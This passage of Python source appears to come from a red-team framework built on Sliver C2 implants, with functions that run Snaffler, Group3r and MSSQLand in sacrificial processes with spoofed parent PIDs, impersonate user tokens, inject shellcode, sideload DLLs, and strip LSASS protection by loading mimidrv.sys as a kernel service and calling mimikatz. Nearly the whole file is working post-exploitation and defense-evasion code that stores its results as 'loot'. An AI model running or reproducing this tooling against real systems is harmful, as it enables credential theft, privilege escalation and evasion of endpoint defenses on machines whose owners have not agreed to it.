        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=3600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"Snaffler error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "snaffler_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                "Snaffler Results",
                file_path=local,
                description=f"Snaffler {arguments} output",
                size_bytes=len(output),
            )
            op.log(f"Snaffler Results collected ({len(output)} bytes)")
        else:
            op.log("Snaffler executed (no output)")
    except Exception as e:
        op.log(f"Snaffler failed: {e}", level="error")


async def run_group3r(op_id: str, session_id: str, params: dict):
    """Execute Group3r .NET assembly for Group Policy enumeration.

    Parameters (from action template):
        filepath: Path to Group3r.exe assembly
        arguments: Arguments to pass to Group3r (default: "-s -w -a 3")
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    arguments = params.get("arguments", "-s -w -a 3").strip()
    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No Group3r binary path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"Group3r binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded Group3r: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    op.log(f"[*] execute-assembly -- group3r {arguments}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=3600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"Group3r error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "group3r_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                "Group3r Results",
                file_path=local,
                description=f"Group3r {arguments} output",
                size_bytes=len(output),
            )
            op.log(f"Group3r Results collected ({len(output)} bytes)")
        else:
            op.log("Group3r executed (no output)")
    except Exception as e:
        op.log(f"Group3r failed: {e}", level="error")


async def run_impersonate(op_id: str, session_id: str, params: dict):
    """Impersonate a user token on the target (Windows only).

    Uses Sliver's impersonate RPC to steal and apply a user's token
    to the current session. Subsequent commands run as the impersonated user.
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    username = params.get("username", "").strip()
    if not username:
        op.log("No username provided", level="error")
        return

    op.log(f"[*] impersonate \"{username}\"")

    try:
        result = await session.impersonate(username)
        result = await _await_beacon_result(result)

        if result.Response and result.Response.Err:
            op.log(f"Impersonate failed: {result.Response.Err}", level="error")
            return

        op.log(f"Successfully impersonated {username}")
    except Exception as e:
        op.log(f"Impersonate failed: {e}", level="error")


async def run_mssqland(op_id: str, session_id: str, params: dict):
    """Execute MSSQLand .NET assembly for MSSQL enumeration and exploitation.

    Builds the MSSQLand CLI:
        /h:<target> /c:<auth> [/u:<user> /p:<pass> /d:<domain>] [/l:"<links>"] /a:<action> ["<action_args>"]
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    target = params.get("target", "").strip()
    auth_method = params.get("auth_method", "token").strip()
    auth_user = params.get("auth_user", "").strip()
    auth_password = params.get("auth_password", "").strip()
    auth_domain = params.get("auth_domain", "").strip()
    links = params.get("links", "").strip()
    action = params.get("mssql_action", "whoami").strip()
    action_args = params.get("action_args", "").strip()

    if not filepath:
        op.log("No MSSQLand binary path provided", level="error")
        return

    if not target:
        op.log("No target hostname provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"MSSQLand binary not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded MSSQLand: {assembly_path.name} ({len(assembly_data)} bytes)")

    # Check quiet flag
    def _is_checked(val):
        if isinstance(val, str):
            return val.lower() not in ("false", "0", "off", "")
        return bool(val)

    quiet = _is_checked(params.get("quiet", True))

    # Build MSSQLand argument string
    parts = [f"/h:{target}", f"/c:{auth_method}"]

    if auth_method in ("local", "entraid", "azure"):
        if auth_user:
            parts.append(f"/u:{auth_user}")
        if auth_password:
            parts.append(f"/p:{auth_password}")
    elif auth_method == "domain":
        if auth_user:
            parts.append(f"/u:{auth_user}")
        if auth_password:
            parts.append(f"/p:{auth_password}")
        if auth_domain:
            parts.append(f"/d:{auth_domain}")

    if quiet:
        parts.append("/s")

    if links:
        parts.append(f'/l:"{links}"')

    if action == "other":
        other_action = params.get("other_action", "").strip()
        if not other_action:
            op.log("No custom action provided", level="error")
            return
        parts.append(f"/a:{other_action}")
    else:
        parts.append(f"/a:{action}")
        if action_args:
            parts.append(f'"{action_args}"')

    arguments = " ".join(parts)

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    op.log(f"[*] execute-assembly -- MSSQLand {arguments}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"MSSQLand error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "mssqland_output.txt", output.encode())
            op.store_loot(
                "enumeration",
                f"MSSQLand {action} — {target}",
                file_path=local,
                description=f"MSSQLand /h:{target} /a:{action}",
                size_bytes=len(output),
            )
            op.log(f"MSSQLand results collected ({len(output)} bytes)")
        else:
            op.log("MSSQLand executed (no output)")
    except Exception as e:
        op.log(f"MSSQLand failed: {e}", level="error")


async def run_generic_assembly(op_id: str, session_id: str, params: dict):
    """Execute a .NET assembly from a local file path.

    Parameters (from action template):
        filepath: Local path to the .NET assembly
        arguments: Arguments to pass to the assembly
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    arguments = params.get("arguments", "").strip()

    if not filepath:
        op.log("No assembly path provided", level="error")
        return

    assembly_path = Path(filepath)
    if not assembly_path.exists():
        op.log(f"Assembly not found: {assembly_path}", level="error")
        return

    assembly_data = assembly_path.read_bytes()
    op.log(f"Loaded assembly: {assembly_path.name} ({len(assembly_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    op.log(f"[*] execute-assembly -- {assembly_path.name} {arguments}")

    try:
        result = await execute_assembly_sacrificial(
            session,
            assembly_data,
            arguments=arguments,
            timeout=600,
            process=proc_cfg["process"],
            ppid=ppid,
            process_args=proc_cfg["process_args"],
        )

        if result.Response and result.Response.Err:
            op.log(f"execute-assembly error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "assembly_output.txt", output.encode())
            op.store_loot(
                "execution",
                f"{assembly_path.name} Output",
                file_path=local,
                description=f"execute-assembly {assembly_path.name} {arguments}",
                size_bytes=len(output),
            )
            op.log(f"Output collected ({len(output)} bytes)")
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("Assembly executed (no output)")
    except Exception as e:
        op.log(f"execute-assembly failed: {e}", level="error")


async def run_generic_shellcode(op_id: str, session_id: str, params: dict):
    """Execute raw shellcode via execute-shellcode.

    Parameters (from action template):
        filepath: Local path to the shellcode binary
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()

    if not filepath:
        op.log("No shellcode path provided", level="error")
        return

    sc_path = Path(filepath)
    if not sc_path.exists():
        op.log(f"Shellcode file not found: {sc_path}", level="error")
        return

    shellcode_data = sc_path.read_bytes()
    op.log(f"Loaded shellcode: {sc_path.name} ({len(shellcode_data)} bytes)")

    sc_cfg = parse_shellcode_params(params)
    shellcode_pid = await resolve_shellcode_pid(session, sc_cfg["shellcode_pid"])
    op.log(f"Injection target: PID {shellcode_pid or 'self'}")

    op.log(f"[*] execute-shellcode -p {shellcode_pid} -- {sc_path.name}")

    try:
        await session.execute_shellcode(data=shellcode_data, rwx=False, pid=shellcode_pid)
        op.log("Shellcode executed (fire-and-forget, output not captured)")
    except Exception as e:
        op.log(f"execute-shellcode failed: {e}", level="error")


async def run_generic_execute(op_id: str, session_id: str, params: dict):
    """Execute a process with arguments using the execute method.

    Parameters (from action template):
        process: Process to execute (default: powershell.exe)
        arguments: Arguments string
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    process = params.get("process", "powershell.exe").strip()
    arguments = params.get("arguments", "").strip()

    if not process:
        op.log("No process specified", level="error")
        return

    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])
    op.log(f"Execute config: PPID {exec_cfg['ppid']} -> {ppid or 'none'}")

    args = arguments.split() if arguments else []
    op.log(f"[*] execute -- {process} {arguments}")

    try:
        result = await execute_long(
            session,
            process,
            args,
            output=True,
            timeout=600,
            ppid=ppid,
        )

        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

        if stderr.strip():
            op.log(f"stderr: {stderr[:500]}", level="warn")

        if stdout.strip():
            safe_name = process.replace("\\", "_").replace(".exe", "") + "_output.txt"
            local = save_loot_file(op.op_id, op.session_id, safe_name, stdout.encode())
            op.store_loot(
                "execution",
                f"{process} Output",
                file_path=local,
                description=f"execute {process} {arguments}",
                size_bytes=len(stdout),
            )
            op.log(f"Output collected ({len(stdout)} bytes)")
            display = stdout[:102400]
            if len(stdout) > 102400:
                display += f"\n\n[... truncated, {len(stdout):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("Executed (no stdout)")
    except Exception as e:
        op.log(f"execute failed: {e}", level="error")


async def run_generic_sideload(op_id: str, session_id: str, params: dict):
    """Sideload a shared library (DLL) in a sacrificial process.

    Parameters (from action template):
        filepath: Local path to the DLL
        arguments: Arguments to pass
        entry_point: DLL entry point function name
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    arguments = params.get("arguments", "").strip()
    entry_point = params.get("entry_point", "").strip()

    if not filepath:
        op.log("No DLL path provided", level="error")
        return

    dll_path = Path(filepath)
    if not dll_path.exists():
        op.log(f"DLL not found: {dll_path}", level="error")
        return

    dll_data = dll_path.read_bytes()
    op.log(f"Loaded DLL: {dll_path.name} ({len(dll_data)} bytes)")

    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log(f"Process config: {proc_cfg['process']} {proc_args_str} (PPID: {proc_cfg['ppid']} -> {ppid or 'none'})")

    ep_display = f" (entry: {entry_point})" if entry_point else ""
    op.log(f"[*] sideload -- {dll_path.name} {arguments}{ep_display}")

    try:
        result = await sideload_with_params(
            session,
            data=dll_data,
            process_name=proc_cfg["process"],
            arguments=arguments,
            entry_point=entry_point,
            ppid=ppid,
            process_args=proc_cfg["process_args"],
            timeout=600,
        )

        if result.Response and result.Response.Err:
            op.log(f"sideload error: {result.Response.Err}", level="error")
            return

        output = result.Result if result.Result else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "sideload_output.txt", output.encode("utf-8"))
            op.store_loot(
                "execution",
                f"{dll_path.name} Output",
                file_path=local,
                description=f"sideload {dll_path.name} {arguments}",
                size_bytes=len(output),
            )
            op.log(f"Output collected ({len(output)} bytes)")
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("Sideload executed (no output)")
    except Exception as e:
        op.log(f"sideload failed: {e}", level="error")


async def run_disable_ppl(op_id: str, session_id: str, params: dict):
    """Disable LSA Protection (PPL) via mimidrv.sys + mimikatz.

    Two modes:
        extension — Upload mimidrv.sys, locate the mimikatz armory extension,
                    register + call it with driver load + PPL removal commands.
        manual   — Upload mimidrv.sys, create/start a kernel service via
                    sc.exe, then sideload mimikatz.exe to remove protection.

    Parameters (from action template):
        mode: "extension" or "manual"
        mimidrv_path: Local path to mimidrv.sys
        mimikatz_path: Local path to mimikatz.exe (manual mode only)
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    mode = params.get("mode", "extension").strip()
    mimidrv_path = Path(params.get("mimidrv_path", "").strip())

    if not mimidrv_path or not mimidrv_path.exists():
        op.log(f"mimidrv.sys not found: {mimidrv_path}", level="error")
        return

    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])

    # Upload mimidrv.sys
    driver_data = mimidrv_path.read_bytes()
    remote_driver = r"C:\Windows\Tasks\mimidrv.sys"
    op.log(f"[*] upload -- {mimidrv_path.name} -> {remote_driver} ({len(driver_data)} bytes)")
    try:
        await upload_overwrite(session, remote_driver, driver_data)
    except Exception as e:
        op.log(f"Upload mimidrv.sys failed: {e}", level="error")
        return

    if mode == "manual":
        mimikatz_path = Path(params.get("mimikatz_path", "").strip())
        if not mimikatz_path or not mimikatz_path.exists():
            op.log(f"mimikatz.exe not found: {mimikatz_path}", level="error")
            return
        await _disable_ppl_manual(op, session, mimikatz_path, remote_driver, ppid, params)
    else:
        await _disable_ppl_extension(op, session, remote_driver, ppid, params)


async def _disable_ppl_extension(op, session, remote_driver, ppid, params):
    """Extension mode: locate mimikatz armory extension, register + call it."""
    import hashlib
    import json as _json
    from .bof import _find_extension_dir

    ext_dir = _find_extension_dir("mimikatz")
    if ext_dir is None:
        op.log(
            "mimikatz extension not found -- install via: armory install mimikatz",
            level="error",
        )
        return

    # Read extension.json to find the binary and entrypoint
    manifest = ext_dir / "extension.json"
    if not manifest.exists():
        op.log(f"extension.json not found in {ext_dir}", level="error")
        return

    meta = _json.loads(manifest.read_text())
    ext_files = meta.get("files", [])
    ext_bin = None
    for entry in ext_files:
        candidate = ext_dir / entry["path"]
        if candidate.exists():
            ext_bin = candidate
            break
    if ext_bin is None:
        op.log(f"mimikatz binary not found in {ext_dir}", level="error")
        return

    ext_data = ext_bin.read_bytes()
    ext_name = hashlib.sha256(ext_data).hexdigest()
    entrypoint = meta.get("entrypoint", "mimikatz")
    init = meta.get("init", "")
    op.log(f"Loaded mimikatz extension: {ext_bin.name} ({len(ext_data)} bytes)")

    # Register the extension on the implant
    try:
        extensions = await session.list_extensions()
        already = ext_name in list(extensions.Names)
    except Exception:
        already = False

    if not already:
        op.log("[*] Registering mimikatz extension on implant")
        await session.register_extension(name=ext_name, data=ext_data, goos="windows", init=init)

    mimi_args = (
        'privilege::debug '
        'token::elevate '
        '!+ '
        '!processprotect /process:lsass.exe /remove '
        'exit'
    )
    op.log(f'[*] call_extension -- mimikatz {mimi_args}')

    try:
        result = await session.call_extension(ext_name, entrypoint, mimi_args.encode("utf-8"))

        if result.Response and result.Response.Err:
            op.log(f"mimikatz error: {result.Response.Err}", level="error")
            return

        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "disable_ppl_output.txt", output.encode())
            op.store_loot(
                "execution",
                "Disable PPL (extension)",
                file_path=local,
                description="mimikatz PPL removal via driver extension",
                size_bytes=len(output),
            )
            op.log(f"Output collected ({len(output)} bytes)")
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("mimikatz executed (no output)")

        op.log("PPL removal complete — LSASS should no longer be protected")
    except Exception as e:
        op.log(f"mimikatz extension call failed: {e}", level="error")


async def _disable_ppl_manual(op, session, mimikatz_path, remote_driver, ppid, params):
    """Manual mode: create kernel service via sc.exe, then sideload mimikatz."""
    # Step 1: clean up any existing mimidrv service, then create
    try:
        await execute_long(session, "cmd.exe", ["/c", "sc stop mimidrv"], output=True, timeout=15, ppid=ppid)
    except Exception:
        pass
    try:
        await execute_long(session, "cmd.exe", ["/c", "sc delete mimidrv"], output=True, timeout=15, ppid=ppid)
    except Exception:
        pass

    sc_create_cmd = f"sc create mimidrv binPath= {remote_driver} type= kernel start= demand"
    sc_create_args = ["/c", sc_create_cmd]
    op.log_cmd("execute", "cmd.exe", sc_create_args)
    try:
        result = await execute_long(session, "cmd.exe", sc_create_args, output=True, timeout=30, ppid=ppid)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"sc create: {stdout.strip()}")
        if stderr.strip():
            op.log(f"sc create stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"sc create failed: {e}", level="error")
        return

    # Step 2: sc start mimidrv
    sc_start_args = ["/c", "sc start mimidrv"]
    op.log_cmd("execute", "cmd.exe", sc_start_args)
    try:
        result = await execute_long(session, "cmd.exe", sc_start_args, output=True, timeout=30, ppid=ppid)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""
        if stdout.strip():
            op.log(f"sc start: {stdout.strip()}")
        if stderr.strip():
            op.log(f"sc start stderr: {stderr.strip()}", level="warn")
    except Exception as e:
        op.log(f"sc start failed: {e}", level="error")
        return

    # Step 3: sideload mimikatz.exe with PPL removal commands
    mimikatz_data = mimikatz_path.read_bytes()
    op.log(f"Loaded mimikatz: {mimikatz_path.name} ({len(mimikatz_data)} bytes)")

    proc_cfg = parse_process_params(params)
    mimi_args = (
        '"privilege::debug" '
        '"token::elevate" '
        '"!processprotect /process:lsass.exe /remove" '
        '"exit"'
    )
    op.log(f'[*] sideload -- mimikatz {mimi_args}')

    try:
        result = await sideload_with_params(
            session,
            data=mimikatz_data,
            process_name=proc_cfg["process"],
            arguments=mimi_args,
            ppid=ppid,
            process_args=proc_cfg["process_args"],
            timeout=120,
        )

        if result.Response and result.Response.Err:
            op.log(f"mimikatz sideload error: {result.Response.Err}", level="error")
            return

        output = result.Result if result.Result else ""
        if output.strip():
            local = save_loot_file(op.op_id, op.session_id, "disable_ppl_output.txt", output.encode("utf-8"))
            op.store_loot(
                "execution",
                "Disable PPL (manual)",
                file_path=local,
                description="mimikatz PPL removal via manual sc driver + sideload",
                size_bytes=len(output),
            )
            op.log(f"Output collected ({len(output)} bytes)")
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("mimikatz sideload executed (no output)")

        op.log("PPL removal complete — LSASS should no longer be protected")
    except Exception as e:
        op.log(f"mimikatz sideload failed: {e}", level="error")
    finally:
        # Clean up: stop and delete the driver service
        try:
            op.log("[*] Cleaning up mimidrv service")
            await execute_long(session, "cmd.exe", ["/c", "sc stop mimidrv"], output=True, timeout=15, ppid=ppid)
            await execute_long(session, "cmd.exe", ["/c", "sc delete mimidrv"], output=True, timeout=15, ppid=ppid)
        except Exception:
            op.log("Could not clean up mimidrv service", level="debug")
